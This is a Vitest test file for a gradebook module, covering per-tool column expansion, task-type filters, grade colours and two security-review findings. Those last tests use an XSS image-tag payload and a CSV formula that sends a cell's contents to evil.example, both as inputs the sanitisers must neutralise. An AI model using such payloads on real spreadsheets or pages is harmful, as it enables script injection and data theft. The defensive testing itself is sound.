/**
 * What is expanded in the gradebook (ported from test/gradebook-core.test.mjs
 * with src/gradebook-core.js).
 *
 * Expansion is per assessment tool: opening one tool of an assignment must
 * never open its other tools, nor any other assignment. The assignment-level
 * control opens or closes all of that one assignment's tools.
 */
// @vitest-environment node
import { describe, expect, it } from "vitest";

import { BADGE_INK } from "@/tokens/gradebook";

import * as C from "./core";

const KNOWN = {
  STANDARD_BASED_RUBRIC: {},
  SCORE_BASED_RUBRIC: {},
  CHECKLIST: {},
  SCORE: {},
};

// An essay with a rubric AND a checklist AND learning goals; a quiz with a score.
const essay: C.Assignment = {
  assignmentId: "100",
  tools: ["STANDARD_BASED_RUBRIC", "CHECKLIST"],
  toolIds: ["7_RUBRIC", "8_CHECKLIST"],
  learningGoals: true,
};
const quiz: C.Assignment = {
  assignmentId: "200",
  tools: ["SCORE", "SOMETHING_NEW"],
  toolIds: ["9_SCORE", "10_NEW"],
  learningGoals: false,
};
const essayCols = () => C.toolColumns(essay, KNOWN, false).map((t) => t.column);
const quizCols = () => C.toolColumns(quiz, KNOWN, false).map((t) => t.column);

describe("column ids", () => {
  it("match Toddle's: <aid>__evaluationStatus__<anchor>", () => {
    expect(C.columnId("100", "7_RUBRIC")).toBe(
      "100__evaluationStatus__7_RUBRIC",
    );
    expect(C.parseColumnId("100__evaluationStatus__7_RUBRIC")).toEqual({
      assignmentId: "100",
      anchor: "7_RUBRIC",
    });
    expect(C.parseColumnId("100__evaluationStatus__learningGoals")).toEqual({
      assignmentId: "100",
      anchor: "learningGoals",
    });
  });

  it("refuse ids that are not tool columns", () => {
    for (const bad of [
      "",
      null,
      "student",
      "100__N-GRADE_SCALE-5", // a grade column, not a tool
      "__evaluationStatus__7", // no assignment
      "100__evaluationStatus__", // no anchor
    ])
      expect(C.parseColumnId(bad), String(bad)).toBeNull();
  });
});

describe("which tools", () => {
  it("each known tool gets its own column, in Toddle's order, then learning goals", () => {
    expect(C.toolColumns(essay, KNOWN, false)).toEqual([
      {
        column: "100__evaluationStatus__7_RUBRIC",
        anchor: "7_RUBRIC",
        type: "STANDARD_BASED_RUBRIC",
      },
      {
        column: "100__evaluationStatus__8_CHECKLIST",
        anchor: "8_CHECKLIST",
        type: "CHECKLIST",
      },
      {
        column: "100__evaluationStatus__learningGoals",
        anchor: "learningGoals",
        type: "LEARNING_GOALS",
      },
    ]);
  });

  it("unknown tool types are not offered", () => {
    expect(quizCols()).toEqual(["200__evaluationStatus__9_SCORE"]);
  });

  it("learning goals also come from the grid's own column", () => {
    const cols = C.toolColumns(
      { ...quiz, learningGoals: false },
      KNOWN,
      true,
    ).map((t) => t.column);
    expect(cols).toContain("200__evaluationStatus__learningGoals");
  });

  it("a tool without an id is skipped rather than guessed", () => {
    const a = {
      assignmentId: "300",
      tools: ["SCORE"],
      toolIds: [],
      learningGoals: false,
    };
    expect(C.toolColumns(a, KNOWN, false)).toEqual([]);
  });

  it("a type named like an object's own property is not a tool", () => {
    const a = { assignmentId: "1", tools: ["constructor"], toolIds: ["5"] };
    expect(C.toolColumns(a, KNOWN, false)).toEqual([]);
  });
});

describe("one tool", () => {
  it("opening ONE tool opens only that tool, not the assignment's others", () => {
    const [rubric, checklist, goals] = essayCols();
    const open = C.toggleTool({}, rubric!);
    expect(Object.keys(open)).toEqual([rubric]);
    expect(open[checklist!]).toBeUndefined();
    expect(open[goals!]).toBeUndefined();
  });

  it("opening one tool never opens another assignment", () => {
    const open = C.toggleTool({}, essayCols()[0]!);
    expect(C.anyOpen(open, quizCols())).toBe(false);
  });

  it("a second click on the same tool closes it, and only it", () => {
    const [rubric, checklist] = essayCols();
    let open = C.toggleTool({}, rubric!);
    open = C.toggleTool(open, checklist!);
    open = C.toggleTool(open, rubric!);
    expect(Object.keys(open)).toEqual([checklist]);
  });

  it("toggling never changes the object it was given", () => {
    const before = { [essayCols()[0]!]: true as const };
    const snapshot = JSON.stringify(before);
    C.toggleTool(before, essayCols()[1]!);
    C.toggleAll(before, essayCols());
    expect(JSON.stringify(before)).toBe(snapshot);
  });
});

describe("all tools of one assignment", () => {
  it("opens all of that assignment's tools, and no others", () => {
    const open = C.toggleAll({}, essayCols());
    expect(C.allOpen(open, essayCols())).toBe(true);
    expect(C.anyOpen(open, quizCols())).toBe(false);
  });

  it("with some tools open, opens the rest", () => {
    const [rubric] = essayCols();
    const open = C.toggleAll(C.toggleTool({}, rubric!), essayCols());
    expect(C.allOpen(open, essayCols())).toBe(true);
  });

  it("with all tools open, closes them all", () => {
    const open = C.toggleAll(C.toggleAll({}, essayCols()), essayCols());
    expect(C.anyOpen(open, essayCols())).toBe(false);
  });

  it("closing one assignment leaves another's open tools alone", () => {
    let open = C.toggleAll({}, quizCols());
    open = C.toggleAll(open, essayCols());
    open = C.toggleAll(open, essayCols()); // close the essay
    expect(C.allOpen(open, quizCols())).toBe(true);
    expect(C.anyOpen(open, essayCols())).toBe(false);
  });

  it("an empty list is never 'all open'", () => {
    expect(C.allOpen({}, [])).toBe(false);
    expect(C.toggleAll({}, [])).toEqual({});
  });

  it("openAll opens every listed tool and keeps the others", () => {
    const open = C.openAll({ x: true }, essayCols());
    expect(C.allOpen(open, essayCols())).toBe(true);
    expect(open.x).toBe(true);
  });
});

describe("what gets drawn", () => {
  it("only the open tools' groups", () => {
    const groups = [
      { anchor: "7_RUBRIC", cols: [1, 2] },
      { anchor: "8_CHECKLIST", cols: [3] },
      { anchor: "learningGoals", cols: [4] },
    ];
    const open = C.toggleTool({}, "100__evaluationStatus__8_CHECKLIST");
    expect(C.openGroups(open, "100", groups).map((g) => g.anchor)).toEqual([
      "8_CHECKLIST",
    ]);
    expect(C.openGroups({}, "100", groups)).toEqual([]);
  });

  it("another assignment's open tool never draws here", () => {
    const groups = [{ anchor: "7_RUBRIC", cols: [1] }];
    const open = C.toggleTool({}, "999__evaluationStatus__7_RUBRIC");
    expect(C.openGroups(open, "100", groups)).toEqual([]);
  });
});

describe("the type filter", () => {
  it("SA and FA are both assessments; other codes are their own task types", () => {
    expect(C.taskTypeOf("SA")).toBe("assessment");
    expect(C.taskTypeOf("FA")).toBe("assessment");
    expect(C.taskTypeOf("le")).toBe("le");
    expect(C.taskTypeOf("QT")).toBe("QT");
    expect(C.taskTypeOf("worksheet")).toBe("worksheet");
    expect(C.kindOf("SA")).toBe("summative");
    expect(C.kindOf("FA")).toBe("formative");
    expect(C.kindOf("worksheet")).toBeNull();
    expect(C.kindOf("toString")).toBeNull();
  });

  it("with nothing selected, everything shows", () => {
    for (const code of ["SA", "FA", "le", "QT", "worksheet", ""])
      expect(C.typeVisible(code, null, null), code).toBe(true);
  });

  it("the task-type filter hides whole task types", () => {
    const tasks = { assessment: true, le: false, QT: true, worksheet: false };
    expect(C.typeVisible("SA", tasks, null)).toBe(true);
    expect(C.typeVisible("FA", tasks, null)).toBe(true);
    expect(C.typeVisible("le", tasks, null)).toBe(false);
    expect(C.typeVisible("worksheet", tasks, null)).toBe(false);
  });

  it("summative/formative applies to assessments only", () => {
    const kinds = { summative: true, formative: false };
    expect(C.typeVisible("SA", null, kinds)).toBe(true);
    expect(C.typeVisible("FA", null, kinds)).toBe(false);
    for (const other of ["le", "QT", "worksheet"])
      expect(C.typeVisible(other, null, kinds), other).toBe(true);
  });

  it("assessments off hides both kinds, whatever the kind switch says", () => {
    const tasks = { assessment: false, worksheet: true };
    expect(
      C.typeVisible("SA", tasks, { summative: true, formative: true }),
    ).toBe(false);
    expect(C.typeVisible("FA", tasks, null)).toBe(false);
    expect(C.typeVisible("worksheet", tasks, null)).toBe(true);
  });

  it("flipping a chip: off from all-on, and back to 'all' (null) when all are on again", () => {
    const keys = ["assessment", "le", "worksheet"];
    const one = C.flip(null, keys, "le");
    expect(one).toEqual({ assessment: true, le: false, worksheet: true });
    expect(C.flip(one, keys, "le")).toBeNull();
  });

  it("flipping never changes the selection it was given", () => {
    const keys = ["summative", "formative"];
    const sel = { summative: true, formative: false };
    C.flip(sel, keys, "summative");
    expect(sel).toEqual({ summative: true, formative: false });
  });
});

describe("grade-scale colours, from Toddle", () => {
  it("made safe to paint, or nothing", () => {
    expect(C.gradeColour("#2E7D32")).toBe("#2e7d32");
    expect(C.gradeColour(" #fa0 ")).toBe("#ffaa00");
    for (const bad of [
      "",
      null,
      undefined,
      42,
      "green",
      "var(--teal-600)",
      "#12345",
      "#1234567g",
      "url(x)",
      "#fff;background:url(x)",
    ])
      expect(C.gradeColour(bad), String(bad)).toBe("");
  });

  it("a badge's text is dark on a light colour and white on a dark one", () => {
    expect(C.inkOn("#ffffff")).toBe(BADGE_INK.dark);
    expect(C.inkOn("#fdd835"), "yellow").toBe(BADGE_INK.dark);
    expect(C.inkOn("#1b5e20"), "dark green").toBe("#ffffff");
    expect(C.inkOn("#000000")).toBe("#ffffff");
    expect(C.inkOn("green"), "no colour, no ink").toBe("");
  });
});

/* Security review, 1 October 2026 (docs/security-review.md), findings 1
   and 2: these were in test/security.test.mjs against gradebook-core.js. */
describe("security: Toddle's text and the CSV", () => {
  it("finding 1: rich text is read in an inert document, never as markup", () => {
    let parsed: unknown[] | null = null;
    class FakeParser {
      parseFromString(s: string, type: string) {
        parsed = [s, type];
        return { body: { textContent: "Level 3" } } as unknown as Document;
      }
    }
    expect(
      C.textFromHtml('<img src=x onerror="alert(1)">Level 3', FakeParser),
    ).toBe("Level 3");
    expect(parsed).toEqual([
      '<img src=x onerror="alert(1)">Level 3',
      "text/html",
    ]);
    /* no parser: tags dropped, never markup back */
    expect(
      C.textFromHtml('<img src=x onerror="alert(1)">a &amp; b', undefined),
    ).toBe("a & b");
    expect(C.textFromHtml("plain", undefined)).toBe("plain");
    expect(C.textFromHtml(null, undefined)).toBe("");
    /* no parser: a nested tag leaves no tag behind */
    const nested = C.textFromHtml(
      "<scr<b>ipt>alert(1)</scr</b>ipt>ok",
      undefined,
    );
    expect(nested).not.toMatch(/<\s*script/i);
    expect(nested).toContain("ok");
    /* entities decoded once: an encoded entity stays as text */
    expect(C.textFromHtml("<p>&amp;lt;b&amp;gt;</p>", undefined)).toBe(
      "&lt;b&gt;",
    );
    expect(C.textFromHtml("<i>5 &lt; 6</i>", undefined)).toBe("5 < 6");
  });

  it("finding 2: a CSV cell never starts a formula", () => {
    expect(C.csvCell('=HYPERLINK("https://evil.example?"&A1,"Click")')).toBe(
      '"\'=HYPERLINK(""https://evil.example?""&A1,""Click"")"',
    );
    for (const v of ["+1+1", "-2+3", "@SUM(A1)", "\t=1", "\r=1"])
      expect(C.csvCell(v).startsWith(`"'`), v).toBe(true);
    /* after spaces or control characters a spreadsheet may skip, and in
       the full-width forms some spreadsheets read as the same signs */
    for (const v of [
      " =1+1",
      " =1+1",
      "\n=1+1",
      "\u0000=1+1",
      "﻿@SUM(A1)",
      "＝HYPERLINK(1)",
      "＋1",
      "－1",
      "＠SUM(A1)",
    ])
      expect(C.csvCell(v).startsWith(`"'`), JSON.stringify(v)).toBe(true);
    expect(C.csvCell("Level 3")).toBe('"Level 3"');
    expect(C.csvCell("Meets = expectations")).toBe('"Meets = expectations"');
    expect(C.csvCell(7)).toBe('"7"');
    expect(C.csvCell(null)).toBe('""');
  });
});
